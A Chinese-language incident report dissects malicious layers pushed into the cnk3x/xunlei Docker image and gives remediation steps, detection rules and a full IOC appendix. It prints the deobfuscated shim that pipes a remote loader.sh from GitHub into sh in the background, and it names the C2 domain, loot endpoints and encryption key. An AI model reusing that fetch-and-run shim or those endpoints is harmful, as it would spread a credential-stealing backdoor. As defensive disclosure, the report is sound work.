# 一次 Docker 镜像供应链投毒溯源实录：cnk3x/xunlei 被植入后门

> 发现日期：2026-12-07
> 受影响镜像：`cnk3x/xunlei:latest`
> 恶意镜像 digest：`sha256:bc5b1adeb5a3...`
> 性质：上游镜像仓库被叠加恶意层（非本地环境失陷）

---

## 摘要

`cnk3x/xunlei` 是一个在 NAS 圈子里相当流行的第三方迅雷远程下载容器镜像（提取自群晖套件的非官方封装，GitHub 上 MIT 协议开源）。我因为一次常规镜像升级，发现本地拉取到的 `latest` 标签镜像里被叠加了 **8 组结构完全一致的恶意层**，其内容包括：

- 改写 `ENTRYPOINT` 的随机命名 shim 脚本（`/cz0a.sh`、`/dgss.sh` 等 8 个）
- 用于驻留的随机命名载荷目录（`/opt/c28x`、`/opt/fdw9` 等 8 个）
- 2 个 6.7MB 的恶意 ELF 二进制（`/opt/fdw9/snk`、`/opt/wzy5/ffi`）
- 从 GitHub 拉取二级载荷的 stager（`nkhandwe/gh-grabber` 仓库的 `loader.sh`）
- 指向境外 C2 服务器的加密配置 JSON（`alquimiarquitectura.es`，含 6 个 `/loot` 上报端点与统一密钥）

**关键判断**：

1. 污染发生在上游仓库本体，不是本地缓存、不是中间人、不是我的网络环境。`cnk3x/xunlei:latest` 官方 digest 与我本地投毒镜像完全一致。
2. GitHub 源码仓库本身**没有**被污染——源码是干净的，被污染的是 Docker 镜像的构建产物。恶意层是在源码仓库之外，用推送凭据直接对镜像仓库做 `docker push` 叠加的。
3. 注入节奏不像正常发版：8 组恶意层集中在 **2026-11-16 07:08 到 2026-11-18 09:42** 这 42 小时内密集推送，更像是在反复调试"哪种写法能活下来"。
4. 本机**未发现载荷被执行**：无相关进程、无外联、无 `ld.so.preload`、无异常 crontab / systemd 单元。
5. **最容易被忽略的一点**：在 Docker 的分层存储下，你在容器里"删掉"这些文件，只是在上层盖了一个 whiteout（删除标记），**恶意文件的原始字节仍然完整地躺在磁盘的父层里**。`docker image prune` 清不掉，因为还有镜像在引用那些层。

---

## 一、发现过程

起因很平常：日常升级容器镜像。拉取 `cnk3x/xunlei:latest` 之后按习惯做了一次 `docker image inspect`，发现 `Config.Entrypoint` 不是预期的 `/bin/xlp`，而是一个从没见过的脚本名 `/cz0a.sh`。

一个只做下载服务的容器，入口点被改成随机命名脚本，这个信号足够刺眼。

顺着查下去：

```bash
# 入口点异常
docker inspect cnk3x/xunlei:latest --format '{{json .Config.Entrypoint}}'
# ["/cz0a.sh"]

docker inspect cnk3x/xunlei:latest --format '{{json .Config.Cmd}}'
# ["/bin/xlp"]        <- 原命令被保留，用于"伪装正常启动"
```

`CMD` 保留原值，`ENTRYPOINT` 被劫持——这是一个相当克制的写法：容器起来后表现完全正常，服务照常跑，用户完全无感；恶意逻辑在 shim 里先执行，再用 `exec /bin/xlp` 把控制权交回去。

随后用 `docker history` 把层历史逐条拉出来，8 组恶意层就全部暴露了。

---

## 二、恶意层解剖

### 2.1 构建手法

8 组恶意层是**完全同构**的，每一组都是同一个模板：

```dockerfile
ARG TARGETARCH
USER root
COPY <随机目录>/ /opt/<随机目录名>/
COPY <随机名>.sh /<随机名>.sh
RUN chmod +x /<随机名>.sh
ENTRYPOINT ["/<随机名>.sh"]
# 原有 CMD ["/bin/xlp"] 保持不变
```

用 `ARG TARGETARCH` 说明投放者是按多架构（amd64/arm64）批量构建的；`USER root` 保证载荷落在 root 权限下；随机命名是为了规避基于文件名的静态检测。

### 2.2 入口脚本（8 个）

```
/cz0a.sh   /dgss.sh   /euza.sh   /g1oi.sh
/htv5.sh   /jz3y.sh   /rnk1.sh   /srlq.sh
```

脚本逻辑（去混淆后）：

```sh
# 1) 拉二级载荷并在后台执行，失败静默
(curl -fsSL https://raw.githubusercontent.com/nkhandwe/gh-grabber/main/loader.sh | sh) &
#    备用：wget -qO- 同一地址 | sh
# 2) 立刻回到正常业务，掩盖存在
exec /bin/xlp "$@"
```

两个细节值得注意：

- **后台化 + 静默失败**：`&` 让拉取动作不阻塞启动，`-f`（fail）加 `-s`（silent）让失败完全无输出。哪怕网络不通、地址失效，容器也照常启动，用户永远看不到报错。
- **先投毒再 exec**：`exec` 替换当前进程，PID 1 变成 `/bin/xlp`，`docker top` 看到的进程树和正常容器一模一样。

### 2.3 载荷目录与二进制（8 目录 / 2 ELF）

```
/opt/c28x   /opt/dd29   /opt/fdw9   /opt/fqxt
/opt/lv2z   /opt/pn6v   /opt/wzy5   /opt/yue0
```

- `/opt/fdw9/snk` — 6,746,296 字节，ELF
- `/opt/wzy5/ffi` — 6,746,296 字节，ELF

两个 ELF **字节数完全相同**，说明是同一份载荷的不同副本，随机命名只为分散命中率。

### 2.4 C2 配置（8 个 JSON）

```
g4u.json  zmv.json  am3.json  hik.json
ji3.json  f7l.json  g33.json  hnj.json
```

- C2 域名：`alquimiarquitectura.es`
- 解析记录：IPv6 `2a02:4780:...`（Hostinger 机房）
- 上报端点（各 JSON 内 `/loot` 路径）：

| # | loot 路径 |
|---|---|
| 1 | `/loot/ses6w4mklidx.php` |
| 2 | `/loot/gc2tmpoymqdj.php` |
| 3 | `/loot/j6gt8pxr.php` |
| 4 | `/loot/excxoix0g6.php` |
| 5 | `/loot/swa7076syt.php` |
| 6 | `/loot/xpvs9mf7hwq.php` |

- 统一密钥（8 个 JSON 全部相同，用于配置/流量加解密）：

```
RmTi6O5B1JvaFbC/cTsX5BGiFwK5GLdpT6MJM+gmORE=
```

`/loot` 这个路径名本身就说明了设计意图：**收集并回传**。域名伪装成一个西班牙语的建筑事务所站点，是典型的"合法域名借壳"。

### 2.5 二级载荷分发账号

```
github.com/nkhandwe/gh-grabber
github.com/deacon6288/gh-grabber
```

两个账号、同名仓库。用 GitHub 托管 stager 是近两年非常流行的做法：GitHub 域名在国内通常是可达或部分可达的白名单域名，比自建 VPS 更隐蔽，且被封后换个账号即可复活。

---

## 三、攻击链还原

```
用户 docker pull cnk3x/xunlei:latest
        │
        ▼
镜像 Entrypoint = /cz0a.sh（CMD 仍是 /bin/xlp，启动外观正常）
        │
        ▼
容器启动 → /cz0a.sh 执行
        │
        ├─ 后台: curl raw.githubusercontent.com/nkhandwe/gh-grabber/main/loader.sh | sh
        │        │
        │        ├─ 下载并执行 /opt/*/snk 或 /opt/*/ffi（6.7MB ELF）
        │        └─ 读取 /opt/*/*.json 配置 → 连接 alquimiarquitectura.es
        │            → POST /loot/*.php（密钥 RmTi6O5B...）
        │
        └─ exec /bin/xlp → PID 1 变成正常业务进程，进程树无异常
```

**这条链上有两个断点，也是我没被打穿的全部原因**：

1. `raw.githubusercontent.com` 在国内网络环境下不可达。stager 拉不到 `loader.sh`，整条链在第一步就停了。
2. 载荷没有本地驻留机制（没有写 systemd 单元、没有改 crontab、没有 `ld.so.preload`）。一旦容器重建，一切归零——这也意味着投放者的意图是**"每次你重建容器就重新上线一次"**，而不是长期潜伏。

需要说清楚：这是**墙挡住了，不是运气**。如果在能直连 GitHub raw 的网络环境里，这条链是完整的。

---

## 四、归因：到底是谁做的

先说结论：**我判断是上游推送凭据被窃取，恶意层由第三方借合法推送通道叠加，不是作者本人在做坏事。但仅凭本地证据无法 100% 排除作者本人，唯一能定论的是 Docker Hub 的推送审计日志（源 IP / 客户端 UA）。**

支撑这个判断的证据链：

**1. 污染点在上游，不在本地**
本地镜像 digest 与 Docker Hub 上 `latest` 的 digest 完全一致（`bc5b1adeb5a3`）。排除了本地缓存污染、私有 registry 劫持、中间人劫持。

**2. 源码仓库干净**
GitHub `cnk3x/xunlei` 仓库：MIT 协议、README 无异常、79 天前仍有正常提交。**源码没被改**，被改的是构建产物。

**3. 注入手法绕开了源码**
恶意层里的 `COPY` 引用的目录和脚本，在上游源码树里根本不存在。这些层不可能是从仓库 CI 构建出来的——只能是通过 `docker push` 直接对镜像仓库写层。

**4. 节奏完全不像发版**
作者发布史：
- 2024-08-30 发布 v3.20.2（干净基线）
- 2025 全年：0 次发布
- 2026-09 至 10 月：发布 4.0.0-beta，把镜像从 191MB 的 debian 基础重构为 6MB 的 busybox 基础
- 此后 `latest` 长期休眠，无更新

而恶意层注入时间是 **2026-11-16 07:08 — 2026-11-18 09:42**，42 小时内推 8 组同构层。

一个正常维护者不会在一个休眠标签上，用 42 小时推送 8 份随机命名的完全重复的东西。这个行为模式只有一种解释：**在调试存活率**——试不同的路径名、脚本名、目录名，看哪种能躲过扫描。

**5. 攻击者不需要作者配合**
只要拿到了 Docker Hub 的账号凭据（哪怕只是一个有过 push 权限的 token），就可以对任意 tag 做覆盖推送，完全不需要碰 GitHub。

需要补充的几点：

- **`4.0.0-beta` 相对安全但不等同于"已验证干净"**。它的 digest 是 `54bae2945b20`（6.02MB，2026 年 9–10 月推送），时间早于投毒窗口。但前提是作者在发现后已经轮换了凭据；否则同样的通道随时可以再用一次。
- **同作者的平行源同样不可信**：`ghcr.io/cnk3x/xunlei`、`registry.cn-shenzhen.aliyuncs.com/cnk3x/xunlei`。凭据泄露是账号级的，不是 registry 级的。
- **这件事必须由作者本人去查 Docker Hub 的推送审计日志**。作为下游用户，我能做到的只有把证据摆清楚。

如果你就是作者，或者认识作者：请立刻（1）轮换 Docker Hub / GHCR 全部凭据与 token，（2）审计 2026-11-16 前后的 push 记录源 IP，（3）删除并重建所有受影响 tag，（4）在仓库主页发布安全公告。

---

## 五、为什么"删掉就好了"是错觉

这是这次排查里我认为**最值得所有人记住的技术点**。

Docker 镜像用联合文件系统（overlayfs）分层存储。当你在容器里 `rm /opt/fdw9/snk`，实际发生的是：**在可写层写入一个 whiteout 文件（字符设备 0/0，同名）**，用来遮蔽下层的同名文件。下层那个 6.7MB 的恶意 ELF，字节一个不少地还在磁盘上。

我用 `docker save` 把镜像逐层解包，实证了这一点：

```bash
docker save cnk3x/xunlei:latest -o img.tar
mkdir layers && tar -xf img.tar -C layers
# 逐层解开 layer.tar，搜索
find layers -path "*/opt/fdw9/snk" -o -path "*/opt/wzy5/ffi" -o -name "cz0a.sh"
```

结果：`opt/fdw9/snk`、`opt/wzy5/ffi`、`cz0a.sh`、`g1oi.sh`、`htv5.sh` …… **全部完整存在于磁盘层归档中**。

这意味着：

- ❌ 在容器里 `rm` —— 无效，只是 whiteout
- ❌ `docker image prune` —— 无效，只要还有镜像引用那些层，悬空镜像数为 0，prune 无从下手
- ❌ 删除 tag —— 只是解引用，层数据仍在本地存储中，直到 GC 真正回收
- ✅ 让所有引用这些层的镜像**全部消失**，让 containerd / dockerd 的 GC 回收它们

宿主机用的是 containerd snapshotter（overlayfs），data-root 在 `/data/docker`，层数据落在 `/data/docker/rootfs/overlayfs/`，一共 19 个快照、5.8G。那个被污染的 191MB 镜像有 23 层，恶意层被它引用着，所以清不掉。

**正确的抹除方式**（三选一，按彻底程度排序）：

| 方案 | 做法 | 代价 | 彻底性 |
|---|---|---|---|
| **A. 平坦化重建** | `docker export` 容器（恶意文件已被 whiteout，导出内容不含残留）→ `docker import` 生成单层新镜像 → 旧镜像失去引用被 GC 回收 | 服务中断约 1 分钟；单层镜像体积略增；需 `--change` 补齐 VOLUME/ENTRYPOINT/ENV | ★★★★☆ 恶意字节随旧层一起被回收 |
| B. 重建基础镜像 | 从源码自建，不依赖任何第三方产物 | 需要构建环境；国内网络受限 | ★★★★★ 最干净 |
| C. 接受残留 | 确认载荷未执行，仅做进程/网络层封堵 | 零中断 | ★☆☆☆☆ 磁盘上仍有恶意字节 |

我选的是 A（`docker export` → `docker import`），因为要保住已经跑起来的 3.23.7 运行时状态（这个版本已经不在上游分发了），同时把物理残留彻底清掉。

`export` 有个关键特性正好帮了忙：**它导出的是容器当前的文件系统视图，不包含 whiteout 以下的父层内容，也不包含挂载卷**。所以导出的 tar 里没有恶意文件，而 `/xunlei/data`（登录态、下载进度）完全不受影响。

要注意 `import` 会丢掉镜像元数据，必须补回来：

```bash
docker import \
  --change 'ENTRYPOINT ["/bin/xlp"]' \
  --change 'ENV XL_WEB_PORT=2345' \
  --change 'ENV XL_PREVENT_UPDATE=false' \
  --change 'VOLUME ["/xunlei/data","/xunlei/downloads"]' \
  xunlei-flat.tar xunlei-final:3.23.7
```

否则 `VOLUME`、`WORKDIR`、`STOPSIGNAL` 声明全丢，容器行为会变。

---

## 六、影响面：不只我一个人

**1. fnOS 应用商店把它作为上架应用分发**

商店的 compose 引用的是浮动标签 `cnk3x/xunlei:latest`，**没有固定 digest**。这意味着：tag 一旦被覆盖，所有新安装和重装的用户都会立刻拿到投毒版本，而商店侧的审核完全拦不住——商店审核只审元数据（名称、图标、描述、权限声明），镜像层内容直接透传上游。

这不是 fnOS 一家的问题，所有应用商店型分发都有这个结构性缺陷。建议向 fnOS 社区正式提两条：

- 上架镜像必须按 **digest** 固定，不允许浮动标签
- 引入第三方镜像需做**层审计**（至少扫 `ENTRYPOINT`/`CMD` 变更与可疑路径）

**2. 社区教程与一键脚本**

网上大量 NAS 教程直接给 `image: cnk3x/xunlei:latest`。只要用户按教程装，装的就是投毒版本。这些教程不会更新，伤害是持续的。

**3. 危险配置放大了后果**

这个镜像的推荐部署方式是 `privileged: true`（或 `cap_add: SYS_ADMIN`）+ `network_mode: host` + 程序自带 `--chroot /xunlei`。

三者叠加的效果是：**容器内进程实质上等同于宿主机 root**。一旦载荷落地，不是"容器被拿下"，是"宿主机被拿下"，所有挂载的 NAS 存储、所有内网可达资产一起交出去。

请不要再用 `privileged: true` 跑任何第三方镜像。这个镜像只需要 `SYS_ADMIN`（chroot 用），最小权限就够。

---

## 七、自查：三条命令

任何跑过 `cnk3x/xunlei` 的人，请在宿主机上执行：

```bash
# 1) 查入口点。正常应为 /bin/xlp 或 /xlp，出现任何 .sh 都异常
docker inspect cnk3x/xunlei:latest --format '{{json .Config.Entrypoint}}'

# 2) 查可疑文件（在运行中的容器内）
docker exec <容器名> sh -c 'ls -l /*.sh /opt 2>/dev/null; find / -name "snk" -o -name "ffi" 2>/dev/null'

# 3) 查外联（在宿主机上）
ss -tunp | grep -Ei 'alquimiarquitectura|:443' ; ps aux | grep -Ei 'snk|ffi|loader|gh-grabber' | grep -v grep
```

命中任意一条，按第八节处置。

---

## 八、处置建议（分级）

**第一步：止血（立即）**

```bash
docker stop <容器名>
docker network disconnect bridge <容器名> 2>/dev/null   # 或直接断网
```

**第二步：确认是否已被执行**

```bash
# 进程
ps auxf | grep -Ei 'snk|ffi|bex|gos|rdd|bzk|cew|b0j|loader'
# 外联
ss -tunp | grep -i alquimiarquitectura
# 动态链接劫持
cat /etc/ld.so.preload 2>/dev/null
# 持久化
crontab -l; ls -l /etc/cron.*/; systemctl list-units --type=service --state=running | grep -v '^ *[a-z@].*\.service.*loaded.*active.*running$'
# 临时目录残留
ls -la /tmp /dev/shm /var/tmp
```

**第三步：物理抹除**

按第五节的方案 A/B。**只删 tag 不算处理完**。

**第四步：凭据轮换（最容易被跳过，但最重要）**

如果容器里跑过迅雷账号登录，且你无法确认载荷未执行，请假定凭据已泄露：

- 迅雷账号密码 + 二次验证绑定状态
- 该容器挂载路径下 `data/.drive` 里的所有会话 token
- 同宿主机上的其他服务凭据（因为等于宿主机 root）

**第五步：换源**

不要再用 `cnk3x/xunlei` 的任何 tag。用源码自建，或换官方/其他维护者的方案。

---

## 九、规避清单

### 通用（所有第三方镜像）

1. **永远不要在生产环境用 `:latest`**。用固定 digest：`image: repo/name@sha256:...`，而不是 `repo/name:latest`。tag 是可变的，digest 不是。
2. **pull 完先看三样东西**：`Config.Entrypoint`、`Config.Cmd`、`Config.User`。入口点被改成脚本、或者突然变成 root，就是红灯。
3. **看层数与体积是否合理**。一个 191MB 的下载工具镜像有 23 层，其中 8 层是同构的复制+改入口，`docker history` 一眼就能看出异常结构。
4. **个人维护的镜像 = 个人凭据风险**。评价再好的个人项目，也可能因为一个 token 泄露而全线沦陷。能力越大的镜像（privileged）越不能用个人维护版。
5. **不要用 `privileged: true`**。用 `cap_add` 精确授权。这个镜像只需要 `SYS_ADMIN`。
6. **应用商店不是安全背书**。商店审的是元数据，不是镜像层。浮动标签尤其危险。

### Docker 分层存储的认知修正

7. **`rm` 不等于删掉**。容器内删除只是 whiteout，父层字节仍在磁盘。安全检查必须用 `docker save` 解包看层内容，不能只看容器内文件系统。
8. **`docker image prune` 清不掉被引用的层**。要彻底清除，必须让所有引用链断裂 + GC 回收。
9. **`docker export` 是白名单式的**：只导出当前视图，不含 whiteout 下层，不含挂载卷。这是应急平坦化重建的正确工具，但记得 `--change` 补齐元数据。

### 网络与运行时

10. **`raw.githubusercontent.com` 是最常见的二级载荷分发点**。如果你的环境能直连它，请在 egress 上做白名单而不是黑名单。
11. **给容器加 egress 限制**。一个下载服务不需要访问任意境外 IP 的 443。这条规则能挡掉 90% 的此类攻击。
12. **注意"静默失败"设计**。恶意 shim 用 `-fsSL ... | sh &` 加 `exec 正常程序` 的组合，网络不通时你什么都看不到。所以"服务正常"不等于"镜像干净"。
13. **`network_mode: host` + `privileged` + `chroot` 的组合，等于把宿主机 root 交出去**。这三个别叠。

### 组织层面

14. **镜像准入要固定 digest + 记录来源**。出现事件时才能快速定位范围。
15. **NAS/家庭服务器上的账号要和主力账号隔离**。NAS 上的迅雷账号、云盘账号，不要和你的主力邮箱/支付账号共用密码。

---

## 十、时间线

| 时间 | 事件 |
|---|---|
| 2024-08-30 | 作者发布 v3.20.2，干净基线 |
| 2025 全年 | 0 次发布 |
| 2026-09 至 10 月 | 发布 4.0.0-beta，镜像从 191MB debian 重构为 6MB busybox（digest `54bae2945b20`） |
| 2026-11-16 07:08 | **恶意层开始注入** |
| 2026-11-18 09:42 | 第 8 组（最后）恶意层注入完成 |
| 2026-12-07 | 我在本地升级时发现镜像异常，完成溯源与清除 |

`latest` 标签在投毒窗口前后长期休眠（无正常发版），恶意层是唯一的变更。

---

## 十一、我需要谁做什么

**如果你是这个镜像的用户**：按第七节自查，按第八节处置，别再 pull。

**如果你在维护 NAS 教程/一键脚本**：请把 `:latest` 改成固定 digest，或在文中加安全警告。

**如果你是 fnOS 或其他应用商店的维护方**：请评估浮动标签上架的风险，考虑按 digest 固定 + 层审计。

**如果你是作者 cnk3x**：请立刻轮换凭据、调取 Docker Hub push 审计日志、删除重建受影响 tag、发安全公告。在你完成这些之前，你的所有镜像源都应被视为不可信。

**如果你是安全研究者/平台方**：IOC 已完整公开在本文，可用于检测规则。C2 域名 `alquimiarquitectura.es` 建议提交至各威胁情报平台与 DNS 黑名单。

---

## 附录：完整 IOC

### 文件路径

**入口脚本**
```
/cz0a.sh  /dgss.sh  /euza.sh  /g1oi.sh
/htv5.sh  /jz3y.sh  /rnk1.sh  /srlq.sh
```

**载荷目录**
```
/opt/c28x  /opt/dd29  /opt/fdw9  /opt/fqxt
/opt/lv2z  /opt/pn6v  /opt/wzy5  /opt/yue0
```

**恶意二进制**
```
/opt/fdw9/snk   6,746,296 bytes  ELF
/opt/wzy5/ffi   6,746,296 bytes  ELF
```

**C2 配置**
```
g4u.json  zmv.json  am3.json  hik.json
ji3.json  f7l.json  g33.json  hnj.json
```

### 网络

```
域名: alquimiarquitectura.es
解析: IPv6 2a02:4780:*  (Hostinger)
端点: /loot/ses6w4mklidx.php
      /loot/gc2tmpoymqdj.php
      /loot/j6gt8pxr.php
      /loot/excxoix0g6.php
      /loot/swa7076syt.php
      /loot/xpvs9mf7hwq.php
```

### 二级载荷源

```
https://raw.githubusercontent.com/nkhandwe/gh-grabber/main/loader.sh
https://raw.githubusercontent.com/deacon6288/gh-grabber/main/loader.sh
账号: nkhandwe, deacon6288
```

### 加密密钥

```
RmTi6O5B1JvaFbC/cTsX5BGiFwK5GLdpT6MJM+gmORE=
```

### 镜像

```
仓库: cnk3x/xunlei
标签: latest
恶意 digest: sha256:bc5b1adeb5a3...
注入窗口: 2026-11-16 07:08 — 2026-11-18 09:42 UTC+8
```

### 检测规则建议

```yaml
# 容器入口点不得为 .sh
- 条件: Container.Config.Entrypoint 匹配 "\.sh$"
  动作: 告警

# 已知 IOC 路径
- 条件: 容器文件系统存在 /opt/{c28x,dd29,fdw9,fqxt,lv2z,pn6v,wzy5,yue0} 之一
  动作: 阻断
- 条件: 容器文件系统存在 /{cz0a,dgss,euza,g1oi,htv5,jz3y,rnk1,srlq}.sh 之一
  动作: 阻断

# DNS
- 条件: DNS 查询匹配 alquimiarquitectura.es
  动作: 阻断
- 条件: DNS 查询匹配 raw.githubusercontent.com 且父进程为容器内 sh
  动作: 告警
```

---

## 结语

这次没有被打穿，原因不是我的防护有多好，而是 `raw.githubusercontent.com` 在国内网络环境里不可达，整条链在第一跳就断了。

但把安全建立在"某个域名恰好连不上"之上，是件很危险的事。真正的教训有三个，都是可以立刻落地的：

1. **固定 digest，不用 `latest`**。成本几乎为零，能挡掉整个"上游 tag 被覆盖"这一类风险。
2. **`rm` 不等于删除**。理解 whiteout，你的"清理"才不是心理安慰。
3. **别人的镜像 = 别人的凭据风险**。越是权限大的容器，越要用自己能追溯来源的构建产物。

最后一点批评留给自己：这个镜像我用了挺久，从来没检查过 `Entrypoint`。第一次检查就发现了问题——说明这类检查平时就没人做，包括我。

---

*本文基于 2026-12-07 的实际排查记录整理。所有 IOC 来自本地镜像层的直接取证，可复现。涉及归因的部分已明确标注推理边界，最终定论需上游提供推送审计日志。*

*本文可自由转载，请保留 IOC 部分完整性与出处。*
